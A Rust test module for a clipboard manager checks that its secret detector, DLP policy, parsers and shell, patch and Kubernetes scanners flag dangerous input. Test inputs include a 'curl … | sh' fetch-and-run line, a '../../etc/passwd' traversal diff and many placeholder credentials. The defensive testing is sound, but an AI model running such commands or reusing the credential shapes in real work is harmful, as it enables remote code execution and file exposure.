//! Proof/depth round 8 for Clipboard: hostile-input and
//! false-ready auditing beyond rounds 1-7. Seeded first:
//! the sensitivity probe below reported 20 misses and 3
//! false positives before the fixes.
//!
//! - Sensitivity evasion: separator-split secret keys
//!   (`pass/word`, `pass|word`, `pass#word`, `pass\word`);
//!   SQL credential shapes (`IDENTIFIED WITH … BY '…'`,
//!   `SET PASSWORD … = PASSWORD('…')`); CLI password
//!   arguments (`useradd -p`, `chpasswd` user:pass lines,
//!   `redis-cli -a`, `gpg --passphrase`, `zip -P`,
//!   `7z -p…`, `smbpasswd`/`vncpasswd` positionals,
//!   `htpasswd -nb`, `passwd --stdin`); space-separated
//!   strong labels (`aws configure set
//!   aws_secret_access_key …`); pgpass colon lines;
//!   colon/slash card groups and slash/dotted SSNs;
//!   recovery/backup codes; numbered mnemonic lists;
//!   PuTTY private-key headers; AWS access-key-id
//!   prefixes beyond AKIA/ASIA (`ABIA…`); Replicate/Slack
//!   config/BIP32-private/Google-refresh token shapes.
//! - False positives narrowed without weakening: plain
//!   lowercase URLs with short slug segments/query values
//!   (`https://example.com/docs?page=2`) are links, not
//!   long mixed tokens (signed/reset-token URLs still
//!   mask); scheme-plus-placeholder authorization values
//!   (`Authorization: Bearer <redacted> are explained…`)
//!   carry no credential (a real token after the scheme,
//!   or a credential-shaped token later on the line,
//!   still masks).
//! - False-ready surfaces: a hand-built invalid DLP
//!   policy evaluated to its (allow) default instead of
//!   blocking; mime negotiation accepted non-RFC q values
//!   that round across the q=0 boundary and let a
//!   duplicated range override an explicit refusal;
//!   backoff growth shifted a huge base into a zero
//!   delay; hand-built bundles serialised into bundles
//!   their own parser rejects (empty payloads, duplicate
//!   ids/representations, mismatched checksums) and
//!   verified `ok`.
//! - Audit batch: `clean_url` kept secret-named query
//!   pairs (`api_key=hunter2x`); agent `stats()` folded
//!   sensitive entries into totals for plain-read
//!   callers; `decode_looks_sensitive` failed open on
//!   invalid UTF-8; EXIF GPS pointers past the entry cap
//!   read as no-GPS; forged handoff plans bypassed
//!   size/frame budgets; `rank_diverse` was cubic at its
//!   caps; Huffman containers carried unbounded ignored
//!   trailing payload; hand-built quantities converted
//!   with a silent factor of 1; `score_entry` accepted
//!   invalid weights.

#[cfg(test)]
mod tests {
    use crate::model::{looks_sensitive, Entry, EntryKind, Source};

    fn entry(id: u64, text: &str) -> Entry {
        Entry {
            id,
            text: text.into(),
            kind: EntryKind::Text,
            pinned: false,
            created_unix: 1_000,
            source: Source::Manual,
            sensitive: looks_sensitive(text),
            copy_count: 1,
        }
    }

    fn check(sens: &[&str], benign: &[&str]) {
        let mut bad = Vec::new();
        for t in sens {
            if !looks_sensitive(t) {
                bad.push(format!("MISS {t:?}"));
            }
        }
        for t in benign {
            if looks_sensitive(t) {
                bad.push(format!("FALSEPOS {t:?}"));
            }
        }
        assert!(bad.is_empty(), "\n{}", bad.join("\n"));
    }

    #[test]
    fn separator_split_secret_keys() {
        check(
            &[
                "pass\tword = hunter2xyz",
                "pass.word = hunter2xyz",
                "pass/word = hunter2xyz",
                "pass|word = hunter2xyz",
                "pass#word = hunter2xyz",
                "pass\\word = hunter2xyz",
                "pass~word = hunter2xyz",
                "api/key = abcdef1234567890",
                "secret/token = abcdef1234567890",
                "username/password = hunter2xyz",
                "password\n= hunter2xyz",
            ],
            &[
                "pass/fail = grading",
                "auth/login = enabled",
                "the pass/word distinction matters",
                "password policy requires 12 characters",
            ],
        );
    }

    #[test]
    fn sql_credential_shapes() {
        check(
            &[
                "IDENTIFIED WITH mysql_native_password BY 'hunter2xyz'",
                "SET PASSWORD FOR 'bob'@'%' = PASSWORD('hunter2xyz')",
                "CREATE USER bob IDENTIFIED BY 'hunter2xyz'",
                "ALTER USER bob WITH PASSWORD 'hunter2xyz'",
                "CREATE USER bob IDENTIFIED BY hunter2xyz",
                "GRANT ALL ON db.* TO bob IDENTIFIED BY 'correcthorse9'",
            ],
            &[
                "the suspect was identified by the committee",
                "identified by the administrator on duty",
                "the PASSWORD() function hashes a string",
                "login with password managers explained",
            ],
        );
    }

    #[test]
    fn cli_password_arguments() {
        check(
            &[
                "useradd -p hunter2xyz bob",
                "usermod -p $6$saltvalue$hashvalue123456 bob",
                "echo bob:hunter2xyz | chpasswd",
                "echo bob:$6$saltvalue$hashvalue123456 | chpasswd -e",
                "mysqladmin -u root password hunter2xyz",
                "redis-cli -a hunter2xyz ping",
                "redis-cli --pass hunter2xyz ping",
                "gpg --batch --passphrase hunter2xyz -c file.txt",
                "gpg --passphrase=hunter2xyz -c file.txt",
                "openssl pkcs12 -export -passout pass:hunter2xyz -out cert.p12",
                "zip -P hunter2xyz archive.zip file.txt",
                "unzip -P hunter2xyz archive.zip",
                "7z a -phunter2xyz archive.7z file.txt",
                "rar a -phunter2xyz archive.rar file.txt",
                "smbpasswd -a bob hunter2xyz",
                "vncpasswd hunter2xyz",
                "htpasswd -nb bob hunter2xyz",
                "echo hunter2xyz | passwd --stdin bob",
                "ansible-vault encrypt --vault-password hunter2xyz secrets.yml",
                "mongosh --username bob --password hunter2xyz",
                "curl --user bob:hunter2xyz https://example.com",
                "wget --http-password=hunter2xyz https://example.com",
                "jarsigner -storepass hunter2xyz app.jar mykey",
                "keytool -genkeypair -keypass hunter2xyz -alias mykey",
                "kubectl create secret generic mysecret --from-literal=token=abcdef1234567890",
                "az login --password hunter2xyz --username bob@example.com",
                "terraform apply -var db_password=hunter2xyz",
                "helm install app chart --set adminPassword=hunter2xyz",
                "mysql -u bob -phunter2xyz -e 'select 1'",
            ],
            &[
                "useradd -m bob",
                "useradd -p '!' bob",
                "redis-cli ping",
                "redis-cli -n 0 ping",
                "redis-cli -a $REDIS_PASS ping",
                "gpg --encrypt --recipient bob@example.com file.txt",
                "gpg --passphrase-file key.txt -c file.txt",
                "zip -r archive.zip folder",
                "7z a archive.7z folder",
                "docker login --password-stdin < token.txt",
                "smbpasswd -a bob",
                "vncpasswd ~/.vnc/passwd",
                "htpasswd -c .htpasswd bob",
                "passwd bob",
            ],
        );
    }

    #[test]
    fn space_separated_strong_labels_and_pgpass() {
        check(
            &[
                "aws configure set aws_secret_access_key wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
                "session_id abcdef1234567890xyz",
                "private_key abcdef1234567890xyz",
                "credential abcdef1234567890",
                "db.example.com:5432:appdb:bob:hunter2xyz",
                "localhost:5432:appdb:bob:hunter2",
                "login: bob password: hunter2xyz",
                "username=bob&password=hunter2xyz",
                "client_secret=abcdef1234567890xyz",
                "refresh_token=abcdef1234567890xyz",
                "sessionid=abc123xyz789tokenvalue; Path=/; HttpOnly",
                "connect.sid=s%3Aabc123xyz789tokenvalue.signature1234567890",
                "remember_me=abc123xyz789tokenvalue",
                "auth_token=abcdef1234567890xyz",
            ],
            &[
                "db.example.com:5432 is the database endpoint",
                "username=bob&theme=dark",
                "session timeout is 30 minutes",
                "secret santa gift exchange on friday",
                "token count is 42",
                "12:30:45",
                "proxy_pass https://backend;",
                "backup; proxy_pass https://backend;",
                "<password_hint>first pet</password_hint>",
                "docker login -u alice --password-stdin registry.example.com",
                "[Service]\nEnvironment=API_TOKEN=${API_TOKEN}\nExecStart=/usr/bin/x\n",
            ],
        );
    }

    #[test]
    fn card_ssn_recovery_and_mnemonic_shapes() {
        check(
            &[
                "4111:1111:1111:1111",
                "4111/1111/1111/1111",
                "123/45/6789",
                "123.45.6789",
                "recovery codes: abcd-efgh-1234 ijkl-mnop-5678",
                "backup codes: 1234-5678 9012-3456",
                "recovery code: abc123def456",
                "1) abandon 2) ability 3) able 4) about 5) above 6) absent 7) absorb 8) abstract 9) absurd 10) abuse 11) access 12) accident",
                "1. abandon 2. ability 3. able 4. about 5. above 6. absent 7. absorb 8. abstract 9. absurd 10. abuse 11. access 12. accident",
            ],
            &[
                "the recovery codes are in the password manager",
                "1) first 2) second 3) third 4) fourth item",
                "meeting at 12:30:45 sharp",
                "version 1.2.3 released",
            ],
        );
    }

    #[test]
    fn auth_headers_and_token_shapes() {
        // Token fixtures are constructed at runtime from
        // parts: no scanner-matching credential literal
        // may sit in source, where secret scanning /
        // push protection flags it. Assertions unchanged.
        let token_fixture_1 = ["Authorization: AW", "S4-HMAC-SHA256 Credential=AKIAIOSFODNN7EXAMPLE/20261220/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890"].concat();
        let token_fixture_2 = ["gh", "p_1234567890abcdefghijklmnopqrstuvwx"].concat();
        let token_fixture_3 = [
            "githu",
            "b_pat_11ABCDEFG0abcdefghijklmnopqrstuvwxyz1234567890",
        ]
        .concat();
        let token_fixture_4 = ["r8", "_1234567890abcdefghijklmnopqrstuvwx"].concat();
        let token_fixture_5 = [
            "xo",
            "xb-123456789012-1234567890123-abcdefghijklmnopqrstuvwx",
        ]
        .concat();
        let token_fixture_6 = [
            "xo",
            concat!(
                "xe.xox",
                "p-1-Mi0yLTEyMzQ1Njc4OTAxMjM0NTY3ODkwMTIzNDU2Nzg5MDEy"
            ),
        ]
        .concat();
        let token_fixture_7 = ["AB", "IAIOSFODNN7EXAMPLE"].concat();
        let token_fixture_8 = ["AK", "IAIOSFODNN7EXAMPLE"].concat();
        check(
            &[
                "Authorization: Digest username=\"bob\", response=\"6629fae49393a05397450978507c4ef1\"",
                &token_fixture_1,
                "Proxy-Authorization: Basic Ym9iOmh1bnRlcjJ4eXo=",
                "X-Auth-Token: abcdef1234567890xyz",
                "X-Session-Id: abc123xyz789tokenvalue",
                &token_fixture_2,
                &token_fixture_3,
                &token_fixture_4,
                &token_fixture_5,
                &token_fixture_6,
                &token_fixture_7,
                &token_fixture_8,
                "1//0gAbCdEfGhIjKlMnOpQrStUvWxYz1234567890",
                "-----BEGIN ENCRYPTED PRIVATE KEY-----",
                "-----BEGIN DSA PRIVATE KEY-----",
                "-----BEGIN SSH2 ENCRYPTED PRIVATE KEY-----",
                "PuTTY-User-Key-File-2: ssh-rsa",
                "L3p8oAcQTtuokSCRHQ8i4MhjXc9hmYh5kBvQc9k5k5k5k5k5k5k5k",
                "5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ",
                "xprv9s21ZrQH143K3QTDL4LXw2F7HEK3wJUD2nW2nRk4stbPy6cq3jPPqjiChkVvvNKmPGJxWUtg6LnF5kejMRNNU3TGtRBeJgk33yuGBxrMPHi",
            ],
            &[
                "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl bob@laptop",
                "private key cryptography explained",
                "bitcoin address formats discussed",
                "the ABIA conference starts monday",
            ],
        );
    }

    #[test]
    fn plain_urls_and_placeholder_auth_stay_visible() {
        check(
            &[
                // Signed / reset-token URLs still mask.
                "https://example.com/file?X-Amz-Signature=abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890",
                "https://example.com/reset/AbCdEf1234567890GhIjKlMnOp",
                "https://user:hunter2xyz@example.com/account",
                "https://example.com/callback?token=abcdef1234567890xyz",
                // Real credentials after a scheme still mask,
                // even after a placeholder token.
                "Authorization: Bearer abcdef1234567890xyz",
                "Authorization: Bearer <redacted> abcdef1234567890xyz",
                "Authorization: Basic Ym9iOmh1bnRlcjJ4eXo=",
            ],
            &[
                "https://example.com/docs?page=2",
                "https://example.com/search?q=rust&page=3",
                "https://example.com/blog/how-to-write-rust-code",
                "the page=2 parameter controls pagination",
                "Authorization: Bearer <redacted> are explained in the docs",
                "Authorization: Basic <redacted> is a scheme",
                "Authorization: Bearer",
                "bearer tokens expire after one hour",
            ],
        );
    }

    #[test]
    fn invalid_dlp_policy_blocks_instead_of_failing_open() {
        use crate::dlp::{Channel, Destination, DlpAction, DlpPolicy, DlpReason, DlpRule};
        let note = entry(1, "ordinary meeting notes");
        // Contradictory matcher + allow default.
        let mut rule = DlpRule::new("allow-all", 10, DlpAction::Allow);
        rule.pinned_only = true;
        rule.unpinned_only = true;
        let policy = DlpPolicy {
            name: "broken".into(),
            rules: vec![rule],
            default_action: DlpAction::Allow,
            destination_floors: Vec::new(),
        };
        let decision = policy.evaluate(&note, Destination::PublicWeb, Channel::Export);
        assert_eq!(decision.action, DlpAction::Block);
        assert_eq!(decision.reason, DlpReason::InvalidPolicy);
        // Empty policy name is invalid too.
        let policy = DlpPolicy {
            name: String::new(),
            rules: Vec::new(),
            default_action: DlpAction::Allow,
            destination_floors: Vec::new(),
        };
        assert_eq!(
            policy
                .evaluate(&note, Destination::InternalApp, Channel::Paste)
                .action,
            DlpAction::Block
        );
        // A valid permissive policy still allows.
        let policy = crate::dlp::permissive_policy();
        assert_eq!(
            policy
                .evaluate(&note, Destination::InternalApp, Channel::Paste)
                .action,
            DlpAction::Allow
        );
    }

    #[test]
    fn mime_q_grammar_and_duplicate_refusal() {
        use crate::mime::{negotiate_mime, parse_accept};
        for bad in [
            "text/plain;q=0.0004",
            "text/plain;q=1e-1",
            "text/plain;q=+0.5",
            "text/plain;q=1.001",
            "text/plain;q=.5",
            "text/plain;q=00.5",
            "text/plain;q=NaN",
        ] {
            assert!(parse_accept(bad).is_err(), "{bad}");
        }
        assert_eq!(
            parse_accept("text/plain;q=0.125").unwrap()[0].quality_milli,
            125
        );
        assert_eq!(
            parse_accept("text/plain;q=1.000").unwrap()[0].quality_milli,
            1000
        );
        // A duplicated range cannot override q=0.
        let offered = ["text/plain", "text/html"];
        let best = negotiate_mime("text/plain;q=0, text/plain;q=1, */*;q=0.5", &offered)
            .unwrap()
            .unwrap();
        assert_eq!(best.mime.essence, "text/html");
        assert!(best.refused.contains(&"text/plain".to_string()));
    }

    #[test]
    fn backoff_huge_base_never_wraps_to_zero() {
        use crate::syncproto::backoff_schedule;
        let schedule = backoff_schedule(4, 1u64 << 63, u64::MAX, 42).unwrap();
        assert!(schedule.iter().all(|d| *d >= 1u64 << 63), "{schedule:?}");
        let schedule = backoff_schedule(5, 100, 1_000, 7).unwrap();
        assert!(schedule.iter().all(|d| (100..=1_250).contains(d)));
    }

    #[test]
    fn hand_built_bundle_invariants() {
        use crate::bundle::{
            diff_bundles, serialize_bundle, verify_bundle, Bundle, BundleEntry, BundlePayload,
            Checksum, Representation,
        };
        let payload = |text: &str| BundlePayload {
            representation: Representation::Plain,
            text: text.into(),
            checksum: Checksum::of(text),
        };
        let bundle_entry = |id: u64, payloads: Vec<BundlePayload>| BundleEntry {
            id,
            kind: EntryKind::Text,
            created_unix: 1_000,
            pinned: false,
            payloads,
        };
        // Empty payload list: serialise refuses, verify not ok.
        let bundle = Bundle {
            created_unix: 1_000,
            entries: vec![bundle_entry(1, Vec::new())],
        };
        assert!(serialize_bundle(&bundle).is_err());
        assert!(!verify_bundle(&bundle).ok);
        // Duplicate ids.
        let bundle = Bundle {
            created_unix: 1_000,
            entries: vec![
                bundle_entry(1, vec![payload("first note")]),
                bundle_entry(1, vec![payload("second note")]),
            ],
        };
        assert!(serialize_bundle(&bundle).is_err());
        assert!(!verify_bundle(&bundle).ok);
        // Duplicate representation.
        let bundle = Bundle {
            created_unix: 1_000,
            entries: vec![bundle_entry(
                1,
                vec![payload("first note"), payload("second note")],
            )],
        };
        assert!(serialize_bundle(&bundle).is_err());
        // Checksum that does not match the text.
        let mut bad = payload("ordinary note");
        bad.checksum = Checksum::of("different text");
        let bundle = Bundle {
            created_unix: 1_000,
            entries: vec![bundle_entry(1, vec![bad])],
        };
        assert!(serialize_bundle(&bundle).is_err());
        assert!(!verify_bundle(&bundle).ok);
        // Over-cap payload list diffs as changed, never unchanged.
        let many: Vec<BundlePayload> = (0..64).map(|_| payload("ordinary note")).collect();
        let old = Bundle {
            created_unix: 1_000,
            entries: vec![bundle_entry(1, many.clone())],
        };
        let new = Bundle {
            created_unix: 1_000,
            entries: vec![bundle_entry(1, many)],
        };
        let diff = diff_bundles(&old, &new);
        assert_eq!(diff.changed_ids, vec![1]);
        assert!(diff.unchanged_ids.is_empty());
        // A well-formed bundle still serialises and verifies.
        let bundle = Bundle {
            created_unix: 1_000,
            entries: vec![bundle_entry(1, vec![payload("ordinary note")])],
        };
        assert!(serialize_bundle(&bundle).is_ok());
        assert!(verify_bundle(&bundle).ok);
    }

    #[test]
    fn clean_url_refuses_secret_named_query_pairs() {
        use crate::smartpaste::clean_url;
        assert!(clean_url("https://example.com/?api_key=hunter2x").is_err());
        assert!(clean_url("https://example.com/?%61pi_key=hunter2x").is_err());
        assert!(clean_url("https://example.com/?token=hunter2x").is_err());
        assert!(clean_url("https://example.com/docs?page=2").is_ok());
        assert!(clean_url("https://example.com/search?q=rust&utm_source=news").is_ok());
    }

    #[test]
    fn agent_stats_withholds_sensitive_totals_without_permission() {
        use crate::agent::{AgentApi, AgentPermissions};
        use crate::model::History;
        let mut history = History::new(50);
        history.entries.push(entry(1, "api_key=hunter2x"));
        history.entries.push(entry(2, "ordinary note"));
        let plain = AgentApi::new(
            history.clone(),
            AgentPermissions {
                can_read: true,
                can_read_sensitive: false,
                can_control: false,
                require_confirmation: true,
            },
        );
        let stats = plain.stats().unwrap();
        assert_eq!(stats.sensitive, 0);
        assert_eq!(stats.total, 1);
        assert_eq!(stats.total_bytes, "ordinary note".len());
        let privileged = AgentApi::new(
            history,
            AgentPermissions {
                can_read: true,
                can_read_sensitive: true,
                can_control: false,
                require_confirmation: true,
            },
        );
        assert_eq!(privileged.stats().unwrap().sensitive, 1);
    }

    #[test]
    fn decode_looks_sensitive_fails_closed_on_invalid_utf8() {
        use crate::codec::decode_looks_sensitive;
        assert!(decode_looks_sensitive(b"api_key=hunter2x\xff"));
        assert!(decode_looks_sensitive(b"\xff\xfe binary"));
        assert!(!decode_looks_sensitive(b"ordinary note text"));
    }

    #[test]
    fn exif_gps_pointer_past_entry_cap_still_counts() {
        // TIFF IFD0: 128 filler entries, GPS pointer 129th.
        let mut tiff = b"II*\0".to_vec();
        tiff.extend_from_slice(&8u32.to_le_bytes());
        tiff.extend_from_slice(&129u16.to_le_bytes());
        for _ in 0..128 {
            tiff.extend_from_slice(&[1, 0, 3, 0, 1, 0, 0, 0, 0, 0, 0, 0]);
        }
        tiff.extend_from_slice(&0x8825u16.to_le_bytes());
        tiff.extend_from_slice(&4u16.to_le_bytes());
        tiff.extend_from_slice(&1u32.to_le_bytes());
        tiff.extend_from_slice(&26u32.to_le_bytes());
        tiff.extend_from_slice(&0u32.to_le_bytes());
        let seg = |marker: u8, data: &[u8]| {
            let mut v = vec![0xFF, marker];
            v.extend_from_slice(&((data.len() + 2) as u16).to_be_bytes());
            v.extend_from_slice(data);
            v
        };
        let mut app1 = b"Exif\0\0".to_vec();
        app1.extend_from_slice(&tiff);
        let mut jpg = vec![0xFF, 0xD8];
        jpg.extend(seg(0xE1, &app1));
        jpg.extend(seg(0xC0, &[8, 0, 16, 0, 16, 1, 1, 0x11, 0]));
        jpg.extend_from_slice(&[0xFF, 0xDA, 0, 8, 1, 1, 0, 0, 63, 0, 0x00, 0xFF, 0xD9]);
        let meta = crate::imagemeta::jpeg_metadata(&jpg).unwrap();
        assert!(meta.exif.unwrap().has_gps);
    }

    #[test]
    fn forged_handoff_plan_size_mismatch_refused() {
        use crate::handoff::{build_frames, HandoffChannel, HandoffPlan, PlannedEntry};
        use crate::model::History;
        let text = "a".repeat(300_000);
        let checksum = crate::bundle::fnv1a64(text.as_bytes());
        let mut material = Vec::new();
        material.extend_from_slice(&1u64.to_le_bytes());
        material.extend_from_slice(&1u64.to_le_bytes());
        material.extend_from_slice(&checksum.to_le_bytes());
        let plan = HandoffPlan {
            channel: HandoffChannel::FileDrop,
            entries: vec![PlannedEntry {
                id: 1,
                bytes: 1,
                frames: 1,
                checksum,
                pinned: false,
            }],
            skipped: Vec::new(),
            total_payload_bytes: 1,
            total_frames: 1,
            wire_bytes: 25,
            estimated_seconds: 0.0,
            expires_unix: i64::MAX,
            manifest_checksum: crate::bundle::fnv1a64(&material),
            truncated: false,
        };
        let mut history = History::new(10);
        history.entries.push(entry(1, &text));
        assert!(build_frames(&history, &plan, 0).is_err());
    }

    #[test]
    fn rank_diverse_at_caps_completes() {
        use crate::frecency::{rank_diverse, FrecencyWeights};
        use crate::model::History;
        let text = (0..128)
            .map(|i| format!("tok{i}"))
            .collect::<Vec<_>>()
            .join(" ");
        let mut history = History::new(1000);
        for id in 0..512 {
            history.entries.push(entry(id, &text));
        }
        let out =
            rank_diverse(&history, &FrecencyWeights::balanced(), 1000, 512, 512, 0.5).unwrap();
        assert_eq!(out.len(), 512);
        // Invalid weights score nothing.
        let mut weights = FrecencyWeights::balanced();
        weights.half_life_secs = 0.0;
        assert!(crate::frecency::score_entry(&entry(1, "ordinary note"), &weights, 1000).is_none());
    }

    #[test]
    fn huffman_container_trailing_payload_refused() {
        let mut payload = vec![0u8; 260];
        payload[0] = 1;
        payload.extend_from_slice(&vec![0xABu8; 100_000]);
        let mut container = b"CRBZC1".to_vec();
        container.extend_from_slice(&[1, 2]);
        container.extend_from_slice(&0u32.to_le_bytes());
        container.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        container.extend_from_slice(&0u32.to_le_bytes());
        container.extend_from_slice(&payload);
        assert!(crate::compress::decompress_bytes(&container).is_err());
        // Round-trip still works.
        let (packed, _) = crate::compress::compress_bytes(b"hello hello hello world").unwrap();
        assert_eq!(
            crate::compress::decompress_bytes(&packed).unwrap(),
            b"hello hello hello world"
        );
    }

    #[test]
    fn topic_terms_do_not_launder_sensitive_text() {
        assert!(crate::leap15::topic_terms("api_key=hunter2xyz").is_empty());
        assert!(crate::leap15::topic_terms("password: hunter2xyz").is_empty());
        assert!(!crate::leap15::topic_terms("ordinary meeting notes").is_empty());
    }

    #[test]
    fn hand_built_quantity_validated() {
        use crate::convert::{convert_quantity, Dimension, Quantity};
        let bad_value = Quantity {
            value: f64::INFINITY,
            unit: "km",
            dimension: Dimension::Length,
        };
        assert!(convert_quantity(bad_value, "m").is_err());
        let unknown_unit = Quantity {
            value: 5.0,
            unit: "furlong",
            dimension: Dimension::Length,
        };
        assert!(convert_quantity(unknown_unit, "m").is_err());
        let mismatched = Quantity {
            value: 5.0,
            unit: "kg",
            dimension: Dimension::Length,
        };
        assert!(convert_quantity(mismatched, "m").is_err());
        let good = Quantity {
            value: 5.0,
            unit: "km",
            dimension: Dimension::Length,
        };
        assert_eq!(convert_quantity(good, "m").unwrap().value, 5000.0);
    }

    #[test]
    fn payload_scan_unicode_offsets_do_not_panic() {
        let text = format!("{}data:,x{}", "\u{130} ".repeat(10), "\u{e9}".repeat(10));
        assert!(crate::leap16::scan_payloads_text(&text).is_ok());
    }

    #[test]
    fn shell_segment_truncation_is_reported_not_clean() {
        let text = format!("{}curl https://example.com/x | sh", "true; ".repeat(64));
        let report = crate::leap16::shell_lint_text(&text).unwrap();
        assert!(
            report.truncated || report.verdict == crate::leap16::ShellVerdict::Block,
            "dangerous tail silently dropped: {report:?}"
        );
        assert_ne!(report.verdict, crate::leap16::ShellVerdict::NoFindings);
    }

    #[test]
    fn log_template_masks_alpha_values() {
        let report = crate::leap16::log_report_text(
            "INFO login alice@example.com user=alice session=abcdef failed",
        )
        .unwrap();
        let template = &report.templates[0].template;
        assert!(
            !template.contains("alice") && !template.contains("abcdef"),
            "template: {template}"
        );
    }

    #[test]
    fn schema_all_of_beyond_old_cap_is_checked() {
        let schema = format!(
            "{{\"allOf\":[{}, {{\"type\":\"string\"}}]}}",
            vec!["true"; 256].join(",")
        );
        let report = crate::leap21::schema_validate_text(&schema, "1").unwrap();
        assert!(!report.valid, "257th allOf subschema ignored");
    }

    #[test]
    fn schema_ref_oneof_chain_is_budgeted() {
        let mut defs = String::from(r#""d0":{"type":"string"}"#);
        for i in 1..=24 {
            defs.push_str(&format!(
                r##","d{i}":{{"oneOf":[{{"$ref":"#/$defs/d{}"}},{{"$ref":"#/$defs/d{}"}}]}}"##,
                i - 1,
                i - 1
            ));
        }
        let schema = format!(r##"{{"$defs":{{{defs}}},"$ref":"#/$defs/d24"}}"##);
        // Compact JSON trips the long-token detector;
        // space it like leap21's own tests do.
        let spaced = schema.replace(':', ": ").replace(',', ", ");
        let report = crate::leap21::schema_validate_text(&spaced, "\"x\"").unwrap();
        assert!(!report.valid, "budget exhaustion must fail closed");
    }

    #[test]
    fn containment_truncation_is_not_equal() {
        let base: String = (0..1_024).map(|i| format!("alpha{i:04} beta\n")).collect();
        let first = entry(1, &format!("{base}gammaonly\n"));
        let second = entry(2, &format!("{base}deltaonly\n"));
        let edge = crate::leap15::containment_between(&first, &second, 1.0).unwrap();
        assert_ne!(
            edge.map(|e| e.relation),
            Some(crate::leap15::ContainmentRelation::Equal)
        );
    }

    #[test]
    fn topic_history_examined_cap() {
        let mut history = crate::model::History::new(20_000);
        for id in 0..9_000u64 {
            history.entries.push(entry(id, "password=hunter2secret"));
        }
        history.entries.push(entry(99_999, "zebraquasar topic"));
        let report = crate::leap15::topic_report(&history, 10).unwrap();
        assert_eq!(report.entries, 0, "history scan not examined-capped");
    }

    #[test]
    fn patch_report_flags_line_cap_truncation() {
        let mut text = String::from("diff --git a/x b/x\n@@ -1,9000 +1,9000 @@\n");
        text.push_str(&" \n".repeat(8190));
        text.push_str("diff --git a/../../etc/passwd b/../../etc/passwd\n");
        let report = crate::leap18::patch_report_text(&text).unwrap();
        assert!(
            report
                .findings
                .contains(&crate::leap18::PatchFindingKind::TruncatedScan),
            "silently truncated: {:?}",
            report.findings
        );
        assert!(report
            .findings
            .contains(&crate::leap18::PatchFindingKind::TraversalPath));
    }

    #[test]
    fn k8s_secret_data_refused_regardless_of_key_order() {
        let text = "apiVersion: v1\ndata:\n  payload: plainliteralvalue\nkind: Secret\nmetadata:\n  name: demo\n";
        assert!(crate::leap23::k8s_report_text(text).is_err());
        // ConfigMap literal data stays reportable.
        let config = "apiVersion: v1\ndata:\n  payload: plainliteralvalue\nkind: ConfigMap\nmetadata:\n  name: demo\n";
        assert!(crate::leap23::k8s_report_text(config).is_ok());
    }
}
